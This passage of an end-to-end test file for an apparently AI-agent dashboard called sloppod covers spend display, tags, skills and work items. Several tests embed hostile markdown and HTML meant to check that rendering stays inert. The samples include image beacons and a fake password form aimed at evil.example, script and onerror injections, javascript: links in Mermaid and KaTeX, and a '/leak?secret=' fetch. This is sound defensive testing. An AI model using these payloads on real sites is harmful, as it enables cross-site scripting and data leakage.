  await expect(row(parked).getByTestId('storage-used')).toHaveText('not measured');
  await expect(row(reviewer).getByTestId('storage-used')).toHaveText('not measured');
  await expect(row(reviewer).getByTestId('storage-reviewer')).toHaveText('reviewer');
  await expect(storage.getByTestId('storage-total')).toContainText(/\d+ not measured/);

  // A volume whose session nobody knows has a group of its own, by its name, and is left alone.
  const unknown = storage.getByTestId('storage-unknown');
  await expect(unknown).toContainText('of no known session');
  await expect(unknown.getByTestId('storage-unknown-volume')).toHaveText('workdir-sloppod-00000000-0000-7000-8000-000000000000');
});

test('what sessions on endpoint models spent shows next to the usage meters, with the budget', async ({ page }) => {
  await page.goto('/');
  const spend = page.getByTestId('spend');
  await expect(spend).toHaveCount(0);
  const at = new Date().toISOString();
  await page.request.post('/_mock/spend', {
    data: {
      total: 2.75,
      keys: [
        { key_id: 'session:1', session_id: '1', name: 'Port the parser', spend: 0.75, max_budget: 5, observed_at: at },
        { key_id: 'credential:2', session_id: null, name: 'litellm', spend: 2, max_budget: null, observed_at: at },
        { key_id: 'session:3', session_id: '3', name: 'Nothing yet', spend: 0, max_budget: 5, observed_at: at },
      ],
    },
  });
  // Pushed, not polled: it shows without a reload.
  await expect(page.getByTestId('spend-total').first()).toHaveText('$2.75 spent');
  const keys = page.getByTestId('spend').first().getByTestId('spend-key');
  await expect(keys).toHaveCount(2);
  await expect(keys.nth(0)).toContainText('Port the parser');
  await expect(keys.nth(0)).toContainText('$0.750 of $5.00');
  await expect(keys.nth(1)).toContainText('litellm');
  await expect(keys.nth(1)).toContainText('$2.00');
  await page.request.post('/_mock/spend', { data: { total: 0, keys: [] } });
  await expect(page.getByTestId('spend')).toHaveCount(0);
});

test('a budget per session is saved with the defaults', async ({ page }) => {
  await page.goto('/settings');
  const defaults = page.getByTestId('session-defaults');
  const budget = defaults.getByTestId('session-budget');
  await budget.fill('2.5');
  await defaults.getByRole('button', { name: 'Save' }).click();
  await expect(defaults.getByRole('button', { name: 'Save' })).toBeDisabled();
  await page.reload();
  await expect(budget).toHaveValue('2.5');
  // Something that isn't a number of dollars is an error, and the budget saved stays.
  for (const typed of ['$5', '1,50', '0']) {
    await budget.fill(typed);
    await expect(defaults.getByTestId('session-budget-error')).toBeVisible();
    await expect(defaults.getByRole('button', { name: 'Save' })).toBeDisabled();
  }
  await page.reload();
  await expect(budget).toHaveValue('2.5');
  await budget.fill('');
  await defaults.getByRole('button', { name: 'Save' }).click();
  await expect(defaults.getByRole('button', { name: 'Save' })).toBeDisabled();
  await page.reload();
  await expect(budget).toHaveValue('');
});

// Everything an agent writes, and what a user pastes, is hostile: none of it may load a remote image, draw a
// form or cover the page.
const HOSTILE = [
  '<b>raw</b> <img src="https://evil.example/?d=1"> <svg><image href="https://evil.example/?d=2"></image></svg>',
  '![tracker](https://evil.example/?d=3)',
  '<form action="https://evil.example/"><input type=password><button>Sign in</button></form>',
  '<div style="position:fixed;inset:0">cover</div>',
  '[run](javascript:alert(1)) - [ ] task',
].join('\n\n');

test('hostile markdown renders inert in messages, highlights and proposals', async ({ page }) => {
  const remote: string[] = [];
  page.on('request', (request) => {
    if (new URL(request.url()).hostname === 'evil.example') remote.push(request.url());
  });
  await page.route('https://evil.example/**', (route) => route.abort());

  const id = await createSession(page, `Look at sloppod\n\n${HOSTILE}`);
  await expect(agentMessages(page).first()).toBeVisible();
  await page.request.post(`/_mock/say?session=${id}&text=${encodeURIComponent(HOSTILE)}`);
  await expect(agentMessages(page).filter({ hasText: 'Sign in' })).toBeVisible();
  await finishTurn(page);
  // A highlight, which the mock makes from a prompt.
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill(`Highlight: ${HOSTILE}`);
  await box.press('Enter');
  await expect(page.getByTestId('highlight-card')).toBeVisible();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  await expectInert(page);
  // Raw HTML reads as it was written.
  await expect(agentMessages(page).filter({ hasText: 'Sign in' }).locator('.markdown').first()).toContainText('<b>raw</b> <img src="https://evil.example/?d=1">');
  await expect(page.getByTestId('highlight-card').locator('.markdown')).toContainText('<form action="https://evil.example/">');
  // An image from another origin is a link showing its alt text.
  await expect(page.getByTestId('highlight-card').getByRole('link', { name: 'tracker' })).toHaveAttribute('href', 'https://evil.example/?d=3');

  // A proposal's body, in a session of its own.
  await createSession(page, `File issues for sloppod with body:\n${HOSTILE}`);
  await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
  await expect(page.getByTestId('proposal-detail').locator('.markdown')).toContainText('<form action="https://evil.example/">');
  await expectInert(page);
  expect(remote).toEqual([]);
});

async function expectInert(page: Page) {
  const markdown = page.locator('.markdown');
  expect(await markdown.count()).toBeGreaterThanOrEqual(2);
  for (const selector of ['form', 'input', 'button', 'svg', 'image', '[style]', '[class]', '[id]', 'img[src^="http"]', 'a[href^="javascript"]']) {
    await expect(markdown.locator(selector), selector).toHaveCount(0);
  }
}

const FENCE = '```';
const RICH = [
  `${FENCE}rust\nfn main() {\n    let answer = 42;\n}\n${FENCE}`,
  `${FENCE}\nplain text, no hint\n${FENCE}`,
  'Inline $e^{i\\pi} + 1 = 0$ and \\(a^2 + b^2\\), and it costs $5 and $10.',
  '$$\n\\int_0^1 x^2 \\, dx = \\frac{1}{3}\n$$',
  '\\[\\sqrt{x}\\]',
  `${FENCE}mermaid\nflowchart LR\n  Start --> Finish\n${FENCE}`,
].join('\n\n');

/** What a diagram's image draws: the SVG in its `data:` URL. */
async function diagramSvg(image: Locator) {
  const src = (await image.getAttribute('src')) ?? '';
  expect(src).toMatch(/^data:image\/svg\+xml;charset=utf-8,/);
  return decodeURIComponent(src.slice(src.indexOf(',') + 1));
}

async function expectRich(message: Locator) {
  const markdown = message.locator('.markdown');
  const keyword = markdown.locator('code.hljs.language-rust span.hljs-keyword').first();
  await expect(keyword).toHaveText('fn');
  // No hint, no highlighting and no guessing.
  const plain = markdown.locator('pre code').filter({ hasText: 'plain text, no hint' });
  await expect(plain).not.toHaveAttribute('class', /./);
  await expect(plain.locator('span')).toHaveCount(0);
  // Inline, display and the bracket forms.
  await expect(markdown.locator('.katex')).toHaveCount(4);
  await expect(markdown.locator('.katex-display')).toHaveCount(2);
  // KaTeX draws a root's sign as SVG.
  await expect(markdown.locator('.katex svg path').first()).toBeAttached();
  // Prices stay prose.
  await expect(markdown.locator('p').filter({ hasText: 'it costs $5 and $10.' })).toHaveCount(1);
  const diagram = markdown.locator('img.mermaid-diagram');
  await expect(diagram).toHaveCount(1);
  expect(await diagramSvg(diagram)).toContain('Finish');
  return { keyword, diagram };
}

test('messages render highlighted code, maths and diagrams, in light and dark', async ({ page }) => {
  await createSession(page, `Look at sloppod\n\n${RICH}`);
  await finishTurn(page);
  await page.request.post(`/_mock/say?session=${page.url().split('/').pop()}&text=${encodeURIComponent(RICH)}`);
  const user = userMessages(page).first();
  const agent = agentMessages(page).last();
  await expectRich(user);
  const { keyword, diagram } = await expectRich(agent);

  const color = () => keyword.evaluate((node) => getComputedStyle(node).color);
  const light = { keyword: await color(), diagram: await diagramSvg(diagram) };
  await page.emulateMedia({ colorScheme: 'dark' });
  await expect(page.locator('html')).toHaveClass(/dark/);
  await expect.poll(color).not.toBe(light.keyword);
  await expect.poll(() => diagramSvg(diagram)).not.toBe(light.diagram);
});

test('code blocks have a button that copies their code', async ({ page, context }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  const id = await createSession(page, 'Look at sloppod');
  await finishTurn(page);
  const text = `Run this:\n\n${FENCE}rust\nfn main() {\n    let a = 1 < 2 && "x" != "y";\n}\n${FENCE}\n\n${FENCE}\nplain & simple\n${FENCE}`;
  await page.request.post(`/_mock/say?session=${id}&text=${encodeURIComponent(text)}`);
  const markdown = agentMessages(page).last().locator('.markdown');
  await expect(markdown.locator('code.hljs.language-rust')).toBeVisible();
  const blocks = markdown.locator('.code-block');
  await expect(blocks).toHaveCount(2);

  // Out of the way until the block is hovered.
  const first = blocks.first().getByRole('button', { name: 'Copy code' });
  await page.mouse.move(0, 0);
  await expect(first).toHaveCSS('opacity', '0');
  await blocks.first().hover();
  await expect(first).toHaveCSS('opacity', '1');
  await first.click();
  await expect(blocks.first().getByRole('button', { name: 'Copied' })).toBeVisible();
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe('fn main() {\n    let a = 1 < 2 && "x" != "y";\n}');

  await blocks.last().hover();
  await blocks.last().getByRole('button', { name: 'Copy code' }).click();
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe('plain & simple');
  // The copied text is the code alone, and the button adds none to the message.
  await expect(markdown).not.toContainText('Copy');

  await page.evaluate(() => {
    navigator.clipboard.writeText = () => Promise.reject(new DOMException('Denied', 'NotAllowedError'));
  });
  await blocks.last().getByRole('button', { name: 'Copy code' }).click();
  await expect(blocks.last().getByRole('button', { name: "Couldn't copy" })).toBeVisible();
  await expect(blocks.last().getByRole('button', { name: 'Copy code' })).toBeVisible({ timeout: 5000 });
});

test('code, maths and diagrams stay inert with hostile input', async ({ page }) => {
  const hostile = [
    `${FENCE}html\n<b>raw</b></code><script>window.pwned = 1</script><img src=x onerror="window.pwned = 2">\n${FENCE}`,
    `${FENCE}\n</code></pre><script>window.pwned = 3</script>\n${FENCE}`,
    `${FENCE}mermaid\nflowchart LR\n  A[Click me] --> B\n  click A "javascript:window.pwned = 4"\n  click B call pwn()\n  C["<img src=x onerror='window.pwned = 5'>"]\n${FENCE}`,
    `${FENCE}mermaid\nthis is not a diagram\n${FENCE}`,
    'Linked $\\href{javascript:window.pwned=6}{here}$ and $\\htmlClass{evil}{x}$ and $\\htmlStyle{position:fixed;inset:0}{y}$ and $\\url{javascript:alert(1)}$.',
    'It costs $5 and $10, not more.',
  ].join('\n\n');
  const id = await createSession(page, 'Look at sloppod');
  await finishTurn(page);
  await page.request.post(`/_mock/say?session=${id}&text=${encodeURIComponent(hostile)}`);
  const markdown = agentMessages(page).last().locator('.markdown');
  await expect(markdown.locator('.katex')).toHaveCount(4);
  await expect(markdown.locator('code.hljs.language-html')).toContainText('<b>raw</b></code><script>');
  await expect(markdown.locator('pre code').filter({ hasText: '</code></pre><script>' })).toHaveCount(1);
  // A diagram Mermaid can't read shows as its source.
  await expect(markdown.locator('code.language-mermaid').filter({ hasText: 'this is not a diagram' })).toHaveCount(1);
  const diagram = markdown.locator('img.mermaid-diagram');
  await expect(diagram).toHaveCount(1);
  const svg = await diagramSvg(diagram);
  expect(svg).toContain('>Click<');
  for (const banned of ['javascript:', 'onerror', 'onclick', '<script', 'foreignObject', 'pwn()']) expect(svg).not.toContain(banned);

  await expect(markdown.locator('p').filter({ hasText: 'It costs $5 and $10, not more.' })).toHaveCount(1);
  for (const selector of ['script', 'a[href^="javascript"]', '.evil', '[style*="fixed"]', 'img[onerror]', '[class*="pwn"]']) {
    await expect(markdown.locator(selector), selector).toHaveCount(0);
  }
  for (const image of await markdown.locator('img').all()) expect(await image.getAttribute('src')).toMatch(/^data:/);
  expect(await page.evaluate(() => (window as unknown as { pwned?: number }).pwned)).toBeUndefined();
});


test('rendering a diagram makes no request, even to this site', async ({ page }) => {
  const requests: string[] = [];
  // What reaches the network: the browser reports an attempt the frame's policy blocks, but it goes no further.
  await page.route('**/leak**', (route) => {
    requests.push(route.request().url());
    return route.fulfill({ status: 404 });
  });
  const id = await createSession(page, 'Look at sloppod');
  await finishTurn(page);
  const pictured = 'flowchart LR\n  A@{ img: "/leak?secret=123", label: "Pictured", h: 60 }\n  A --> B';
  const plain = 'flowchart LR\n  Still --> Drawn';
  const text = [pictured, plain].map((source) => `${FENCE}mermaid\n${source}\n${FENCE}`).join('\n\n');
  await page.request.post(`/_mock/say?session=${id}&text=${encodeURIComponent(text)}`);
  const markdown = agentMessages(page).last().locator('.markdown');
  await expect(markdown.locator('img.mermaid-diagram')).toHaveCount(1);
  expect(await diagramSvg(markdown.locator('img.mermaid-diagram'))).toContain('Drawn');
  // Mermaid draws in a frame that may load nothing, so the image node can't load and the diagram shows as its source.
  await expect(markdown.locator('code.language-mermaid')).toContainText('/leak?secret=123');
  expect(requests).toEqual([]);
});

test('a diagram in a message still streaming in shows as its source until the message is done', async ({ page }) => {
  const id = await createSession(page, 'Look at sloppod');
  // The turn waits on the user; what the agent says meanwhile is the last thing in a running turn.
  await expect(permissionCard(page)).toBeVisible();
  await page.request.post(
    `/_mock/say?session=${id}&text=${encodeURIComponent(`${FENCE}mermaid\nflowchart LR\n  Half --> Way\n${FENCE}`)}`,
  );
  const message = agentMessages(page).filter({ hasText: 'Half --> Way' });
  await expect(message.locator('code.language-mermaid')).toBeVisible();
  await expect(message.locator('img.mermaid-diagram')).toHaveCount(0);
  await finishTurn(page);
  await expect(agentMessages(page).locator('img.mermaid-diagram')).toHaveCount(1);
});
test('sessions are tagged with their repository, and the list narrows to tags (ADR 31)', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  // Through their turns with nothing waiting on the user: on a phone the dashboard has those as cards, not the list.
  const tagged = await quietSession(page, 'tag me with the repository of sloppod');
  const untagged = await quietSession(page, 'leave me without any tag at all');
  const session = await (await page.request.get(`/api/v1/sessions/${tagged}`)).json();
  expect(session.tags.map((tag: { name: string }) => tag.name)).toEqual(['bo0tzz/sloppod']);

  // The home page has the whole list, filter and all, where there's no sidebar for it.
  await page.setViewportSize({ width: 390, height: 844 });
  await page.goto('/');
  const list = page.getByTestId('all-sessions').getByTestId('session-list');
  const row = (id: string) => list.locator(`a[href="/sessions/${id}"]`);
  await expect(row(tagged)).toBeVisible();
  await expect(row(untagged)).toBeVisible();
  // The repository's tag isn't repeated under the repository.
  await expect(row(tagged).getByTestId('session-tag')).toHaveCount(0);

  const filter = page.getByTestId('tag-filter');
  await filter.getByRole('button', { name: 'Untagged' }).click();
  await expect(filter.getByRole('button', { name: 'Untagged' })).toHaveAttribute('aria-pressed', 'true');
  await expect(row(untagged)).toBeVisible();
  await expect(row(tagged)).toBeHidden();

  // More than one tag shows the sessions carrying any of them; it lasts across a reload.
  await filter.getByRole('button', { name: 'bo0tzz/sloppod' }).click();
  await page.reload();
  await expect(row(untagged)).toBeVisible();
  await expect(row(tagged)).toBeVisible();
  await filter.getByRole('button', { name: 'Untagged' }).click();
  await expect(row(untagged)).toBeHidden();
  await expect(row(tagged)).toBeVisible();

  await filter.getByRole('button', { name: 'Show all' }).click();
  await expect(row(untagged)).toBeVisible();
});

test("a session's tags are added and taken off in its details (ADR 31)", async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  const id = await createSession(page, 'Add a label to this one in sloppod');
  const editor = page.getByTestId('side-panel').getByTestId('session-tags-editor');
  await expect(editor.getByTestId('session-tag')).toHaveText(['bo0tzz/sloppod']);

  const name = `ui-${Date.now()}`;
  const field = editor.getByRole('combobox', { name: 'Add a tag' });
  await field.fill(name);
  await field.press('Enter');
  await expect(editor.getByTestId('session-tag')).toHaveText(['bo0tzz/sloppod', name]);
  await expect(field).toHaveValue('');
  // The session list shows it.
  const row = page.getByTestId('sidebar').locator(`a[href="/sessions/${id}"]`);
  await expect(row.getByTestId('session-tag')).toHaveText([name]);

  // The sidebar's list narrows to it too.
  const filter = page.getByTestId('sidebar').getByTestId('tag-filter');
  await filter.getByRole('button', { name: 'Tags' }).click();
  await filter.getByRole('button', { name }).click();
  await expect(page.getByTestId('sidebar').getByTestId('session-row')).toHaveCount(1);

  await editor.getByRole('button', { name: `Remove the tag ${name}` }).click();
  await expect(editor.getByTestId('session-tag')).toHaveText(['bo0tzz/sloppod']);
  await expect(row.getByTestId('session-tag')).toHaveCount(0);
  const session = await (await page.request.get(`/api/v1/sessions/${id}`)).json();
  expect(session.tags.map((tag: { name: string }) => tag.name)).toEqual(['bo0tzz/sloppod']);
});

test('Settings lists the tags, and adds, renames, instructs, merges and deletes them (ADR 31)', async ({ page }) => {
  const suffix = Date.now();
  const id = await createSession(page, 'Something to tag for the settings');
  await page.request.post(`/api/v1/sessions/${id}/tags`, { data: { name: `homelab-${suffix}` } });

  await page.goto('/settings');
  const section = page.getByTestId('tags-section');
  const tag = (name: string) => section.getByTestId('tag').filter({ has: page.getByTestId('tag-name').getByText(name, { exact: true }) });
  await expect(tag(`homelab-${suffix}`)).toContainText('1 session');

  // A new tag, with a rule; unused, it's folded away under the rest.
  await section.getByRole('button', { name: 'Add tag' }).click();
  const form = section.getByTestId('tag-form');
  await form.getByLabel('Name').fill(`immich-${suffix}`);
  await form.getByLabel('Repositories').fill('immich-app/*');
  await form.getByRole('button', { name: 'Save' }).click();
  await expect(form).toBeHidden();
  await expect(tag(`immich-${suffix}`)).toBeHidden();
  await section.getByRole('button', { name: /^Show \d+ unused$/ }).click();
  await expect(tag(`immich-${suffix}`)).toContainText('immich-app/*');

  // Renamed, and given instructions.
  await tag(`homelab-${suffix}`).getByRole('button', { name: `Edit homelab-${suffix}` }).click();
  await form.getByLabel('Name').fill(`home-${suffix}`);
  await form.getByLabel('Instructions').fill('  Keep it in the homelab repo.  ');
  await form.getByRole('button', { name: 'Save' }).click();
  await expect(tag(`home-${suffix}`)).toBeVisible();
  await expect(tag(`home-${suffix}`).getByTestId('tag-instructions')).toBeVisible();
  const tags = await (await page.request.get('/api/v1/tags')).json();
  expect(tags.find((t: { name: string }) => t.name === `home-${suffix}`).instructions).toBe('Keep it in the homelab repo.');
  let session = await (await page.request.get(`/api/v1/sessions/${id}`)).json();
  expect(session.tags.map((tag: { name: string }) => tag.name)).toEqual([`home-${suffix}`]);

  // Merged: the other tag gains its session, rules and instructions.
  await tag(`home-${suffix}`).getByRole('button', { name: `Merge home-${suffix} into another tag` }).click();
  await section.getByTestId('tag-merge').getByRole('combobox').click();
  await page.getByRole('option', { name: `immich-${suffix}` }).click();
  await section.getByTestId('tag-merge').getByRole('button', { name: 'Merge' }).click();
  await expect(tag(`home-${suffix}`)).toHaveCount(0);
  await expect(tag(`immich-${suffix}`)).toContainText('1 session');
  await expect(tag(`immich-${suffix}`).getByTestId('tag-instructions')).toBeVisible();
  session = await (await page.request.get(`/api/v1/sessions/${id}`)).json();
  expect(session.tags.map((tag: { name: string }) => tag.name)).toEqual([`immich-${suffix}`]);

  // Deleted, after asking.
  await tag(`immich-${suffix}`).getByRole('button', { name: `Delete immich-${suffix}` }).click();
  await page.getByRole('dialog').getByRole('button', { name: 'Delete' }).click();
  await expect(tag(`immich-${suffix}`)).toHaveCount(0);
  session = await (await page.request.get(`/api/v1/sessions/${id}`)).json();
  expect(session.tags).toEqual([]);
});

test('Settings writes skills, adds one from GitHub and updates it after showing the diff (#403)', async ({ page }) => {
  await page.goto('/settings');
  const section = page.getByTestId('skills-section');
  const skill = (name: string) => section.getByTestId('skill').filter({ has: page.getByTestId('skill-name').getByText(name, { exact: true }) });
  await expect(section).toContainText('No skills yet.');

  // Written here: a SKILL.md and a script.
  await section.getByRole('button', { name: 'Write a skill' }).click();
  const form = section.getByTestId('skill-form');
  await form.getByLabel('SKILL.md').fill('---\nname: Bad Name\ndescription: Plain words.\n---\n');
  await form.getByRole('button', { name: 'Save' }).click();
  await expect(form).toContainText("isn't a skill name");
  await form.getByLabel('SKILL.md').fill('---\nname: plain-words\ndescription: Plain words.\n---\n\nWrite plainly.\n');
  await form.getByRole('button', { name: 'Add a file' }).click();
  await form.getByLabel('File path').fill('scripts/check.sh');
  await form.getByLabel('Content of scripts/check.sh').fill('#!/bin/sh\n');
  await form.getByLabel('Executable').check();
  await form.getByRole('button', { name: 'Save' }).click();
  await expect(form).toBeHidden();
  await expect(skill('plain-words').getByTestId('skill-source')).toContainText('Written here · 2 files');
  const [written] = await (await page.request.get('/api/v1/skills')).json();
  expect(written.files).toContainEqual({ path: 'scripts/check.sh', size: 10, executable: true });

  // From GitHub, at the commit its default branch is at.
  await section.getByRole('button', { name: 'Add from a repository' }).click();
  const fetch = section.getByTestId('skill-fetch');
  await fetch.getByLabel('Repository').fill('Dodaios/ste80-humanizer');
  await fetch.getByRole('button', { name: 'Fetch' }).click();
  await expect(fetch.getByTestId('skill-fetched')).toContainText('ste80-humanizer');
  await expect(fetch.getByTestId('skill-fetched')).toContainText('at 4f1c2d3');
  await fetch.getByRole('button', { name: 'Add skill' }).click();
  await expect(fetch).toBeHidden();
  await expect(skill('ste80-humanizer').getByTestId('skill-source')).toContainText('From Dodaios/ste80-humanizer at 4f1c2d3 · 2 files');

  // Updated to another commit, only once its diff is shown.
  await skill('ste80-humanizer').getByRole('button', { name: 'Update ste80-humanizer' }).click();
  await expect(fetch.getByLabel('Repository')).toHaveValue('Dodaios/ste80-humanizer');
  await fetch.getByLabel('Branch, tag or commit').fill('v5');
  await fetch.getByRole('button', { name: 'Fetch' }).click();
  const changes = fetch.getByTestId('skill-changes');
  await expect(changes.getByTestId('diff')).toHaveCount(2);
  await expect(changes).toContainText('references/new.md');
  await expect(changes).toContainText('5.0.0');
  await fetch.getByRole('button', { name: 'Update to 9a8b7c6' }).click();
  await expect(fetch).toBeHidden();
  await expect(skill('ste80-humanizer').getByTestId('skill-source')).toContainText('at 9a8b7c6 · 3 files');

  // Deleted, after asking.
  await skill('plain-words').getByRole('button', { name: 'Delete plain-words' }).click();
  await page.getByRole('dialog').getByRole('button', { name: 'Delete' }).click();
  await expect(skill('plain-words')).toHaveCount(0);
  await expect(section.getByTestId('skill')).toHaveCount(1);
});


test('a skill a session proposes is reviewed as its files, then as a diff when it updates one (propose_skill)', async ({ page }) => {
  await createSession(page, 'Propose a skill for releases');
  const card = page.getByTestId('proposal-card');
  await expect(card).toHaveAttribute('data-kind', 'sloppod.skill.save');
  await expect(card.getByTestId('proposal-card-title')).toHaveText('Add the skill release');
  await card.getByRole('button', { name: 'Review' }).click();
  const detail = page.getByTestId('proposal-detail');
  await expect(detail.getByTestId('proposal-title')).toHaveText('Add the skill release');
  await expect(detail).toContainText('Written by the session, 2 files');
  await expect(detail.getByTestId('proposal-reason')).toContainText('You cut releases by hand');
  // A new skill's files, every one shown as added.
  await expect(detail.getByTestId('skill-changes').getByTestId('diff')).toHaveCount(2);
  await expect(detail.getByTestId('skill-changes')).toContainText('git tag');
  await page.getByRole('button', { name: 'Add skill', exact: true }).click();
  await expect(detail).toBeHidden();
  await expect(page.getByTestId('system-notice')).toContainText('The user has the skill release now');
  const skills: { id: string; name: string }[] = await (await page.request.get('/api/v1/skills')).json();
  const release = skills.find((skill) => skill.name === 'release');
  expect(release).toBeDefined();

  try {
    // Proposed again with a changed script, it's an update, shown as what changes.
    await createSession(page, 'Propose a skill for releases again');
    await expect(card.getByTestId('proposal-card-title')).toHaveText('Update the skill release');
    await card.getByRole('button', { name: 'Review' }).click();
    await expect(detail).toContainText('What changes from your release');
    const changes = detail.getByTestId('skill-changes');
    await expect(changes.getByTestId('diff')).toHaveCount(1);
    await expect(changes).toContainText('git push --tags');
    await expect(page.getByRole('button', { name: 'Update skill', exact: true })).toBeVisible();
  } finally {
    await page.request.delete(`/api/v1/skills/${release!.id}`);
  }
});

test('a new tag a session proposes is reviewed with its reason, and approving tags the session with it (add_tag)', async ({ page }) => {
  const id = await createSession(page, 'Please propose a new tag');
  const card = page.getByTestId('proposal-card');
  await expect(card).toHaveAttribute('data-kind', 'sloppod.tag.create');
  await expect(card.getByTestId('proposal-card-title')).toHaveText('Create the tag photos and tag the session with it');
  await card.getByRole('button', { name: 'Review' }).click();
  const detail = page.getByTestId('proposal-detail');
  await expect(detail.getByTestId('proposal-reason')).toContainText('none of your tags says so');
  await expect(detail).toContainText('only a name');
  await page.getByRole('button', { name: 'Create tag', exact: true }).click();
  await expect(detail).toBeHidden();
  await expect(page.getByTestId('system-notice')).toContainText('The tag photos is created');
  const session: { tags: { name: string }[] } = await (await page.request.get(`/api/v1/sessions/${id}`)).json();
  expect(session.tags.map((tag) => tag.name)).toContain('photos');
  const tags: { id: string; name: string; rules: string[]; instructions: string | null }[] = await (await page.request.get('/api/v1/tags')).json();
  const photos = tags.find((tag) => tag.name === 'photos');
  expect(photos).toMatchObject({ rules: [], instructions: null });
  await page.request.delete(`/api/v1/tags/${photos!.id}`);
});

test('a new session can be started for a ready work item, which it claims', async ({ page }) => {
  const graph = '0192f000-0000-7000-8000-000000000001';
  const title = `Tidy the parser ${Math.random().toString(36).slice(2, 8)}`;
  const created = await page.request.post(`/api/v1/work/graphs/${graph}/items`, {
    data: { title, description: 'All of it.', after: null },
  });
  const item = await created.json();
  const linked = await page.request.post(`/api/v1/work/items/${item.id}/links`, {
    data: { kind: 'issue', target: 'bo0tzz/sloppod#9001', role: 'completes' },
  });
  expect(linked.status()).toBe(201);

  await openNewSession(page);
  // Picking it starts the session at once, with the repository the item links.
  const posted = page.waitForRequest((request) => request.method() === 'POST' && request.url().endsWith('/api/v1/sessions'));
  await page.getByTestId('new-ready').getByRole('button', { name: title }).click();
  const sent = (await posted).postDataJSON();
  expect(sent.prompt).toBe(`Work on "${title}".`);
  expect(sent.work_item).toBe(item.id);
  expect(sent.grants).toContainEqual({ capability: 'repo', params: { repo: 'bo0tzz/sloppod' } });
  expect(sent.grants).toContainEqual({ capability: 'work', params: { graph, level: 'plan' } });
  await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
  const session = page.url().split('/').pop();
  const claimed = await (await page.request.get(`/api/v1/work/items/${item.id}`)).json();
  expect(claimed.state).toBe('active');
  expect(claimed.links).toContainEqual(expect.objectContaining({ kind: 'session', target: session, role: 'completes' }));

  // Claimed, it isn't offered again.
  await openNewSession(page);
  await expect(page.getByTestId('new-ready').getByRole('button', { name: title })).toHaveCount(0);
});

test('a session can be started for any open item from its graph', async ({ page }) => {
  const graph = '0192f000-0000-7000-8000-000000000001';
  const title = `Rename the flags ${Math.random().toString(36).slice(2, 8)}`;
  // Last in the graph, so not among the few ready ones the new-session page offers itself.
  const item = await (await page.request.post(`/api/v1/work/graphs/${graph}/items`, { data: { title } })).json();
  await page.request.post(`/api/v1/work/items/${item.id}/links`, {
    data: { kind: 'issue', target: 'bo0tzz/memini#12', role: 'completes' },
  });

  await page.goto(`/work/${graph}`);
  await page.getByTestId('work-ready').getByRole('link', { name: `Start a session for ${title}` }).click();
  await expect(page).toHaveURL(new RegExp(`/new\\?item=${item.id}$`));
  await expect(page.getByTestId('new-work-item')).toContainText(title);
  await expect(page.getByRole('textbox', { name: 'Prompt' })).toHaveValue(`Work on "${title}".`);
  const card = page.getByTestId('starting-card');
  await expect(card.getByTestId('starting-repo').getByRole('combobox', { name: 'Repository' })).toHaveValue('bo0tzz/memini');

  await page.getByRole('textbox', { name: 'Prompt' }).press('Enter');
  await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
  const claimed = await (await page.request.get(`/api/v1/work/items/${item.id}`)).json();
  expect(claimed.state).toBe('active');
  expect(claimed.links).toContainEqual(expect.objectContaining({ kind: 'session', target: page.url().split('/').pop(), role: 'completes' }));

  // Claimed, it can't be started again from the graph.
  await page.goto(`/work/${graph}`);
  await expect(page.getByRole('link', { name: `Start a session for ${title}` })).toHaveCount(0);
});

test('work items named in messages show as links to them, by title', async ({ page, context }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  const graph = '0192f000-0000-7000-8000-000000000001';
  const title = `Tidy the flags ${Math.random().toString(36).slice(2, 8)}`;
  const item = await (await page.request.post(`/api/v1/work/graphs/${graph}/items`, { data: { title } })).json();
  await createSession(page, `mention work item ${item.id}`);

  // A link keeps its text; the bare id and the one in a code span show the title. An id that isn't an item stays text.
  const message = agentMessages(page).filter({ hasText: 'Took' });
  const links = message.locator(`a[href="/work/${item.id}"]`);
  await expect(links).toHaveText(['it', title, title]);
  await expect(message).toContainText("00000000-0000-4000-8000-000000000000 isn't one");
  await expect(links.first()).not.toHaveAttribute('target');
  // The tool card links the item the call touched.
  await expandFolds(page);
  await expect(page.getByTestId('tool-work-items').getByRole('link', { name: title })).toBeVisible();

  // A link to an item pasted into the box becomes one with its title, which the message then shows.
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  const box = page.getByRole('textbox', { name: 'Prompt' });
  const url = new URL(`/work/${item.id}`, page.url()).href;
  await page.evaluate((text) => navigator.clipboard.writeText(text), url);
  await box.fill('About ');
  await box.press('ControlOrMeta+v');
  const link = `[${title}](/work/${item.id})`;
  await expect(box).toHaveValue(`About ${link}`);
  // Pasted again, it's the new paste that's replaced, not the link already there, which holds the id too.
  await box.pressSequentially(' and ');
  await page.evaluate((text) => navigator.clipboard.writeText(text), item.id);
  await box.press('ControlOrMeta+v');
  await expect(box).toHaveValue(`About ${link} and ${link}`);
  await box.press('Enter');
  await expect(userMessages(page).last().locator(`a[href="/work/${item.id}"]`)).toHaveText([title, title]);

  // It opens in the app, in the item's graph.
  await links.first().click();
  await expect(page).toHaveURL(new RegExp(`/work/${graph}\\?item=${item.id}$`));
  await expect(page.getByRole('dialog').filter({ has: page.getByTestId('work-item-detail') })).toContainText(title);
});

test('a repository only the work item names is added as the work item\'s', async ({ page }) => {
  const graph = '0192f000-0000-7000-8000-000000000001';
  const title = `Prune the cache ${Math.random().toString(36).slice(2, 8)}`;
  // It links no issue: the repository is only in its description.
  const item = await (
    await page.request.post(`/api/v1/work/graphs/${graph}/items`, { data: { title, description: 'In bo0tzz/memini.' } })
  ).json();
  await page.goto(`/new?item=${item.id}`);
  await expect(page.getByRole('textbox', { name: 'Prompt' })).toHaveValue(`Work on "${title}".`);
  const card = page.getByTestId('starting-card');
  await expect(card.getByTestId('starting-repo').getByRole('combobox', { name: 'Repository' })).toHaveValue('bo0tzz/memini');
  await expect(card.getByTestId('starting-source')).toHaveText('Added bo0tzz/memini, from the work item');
});

test("a work item's repository only a token reaches starts with the token its graph's autopilot settings grant it with", async ({ page }) => {
  const token: { id: string } = await (
    await page.request.post('/api/v1/credentials', {
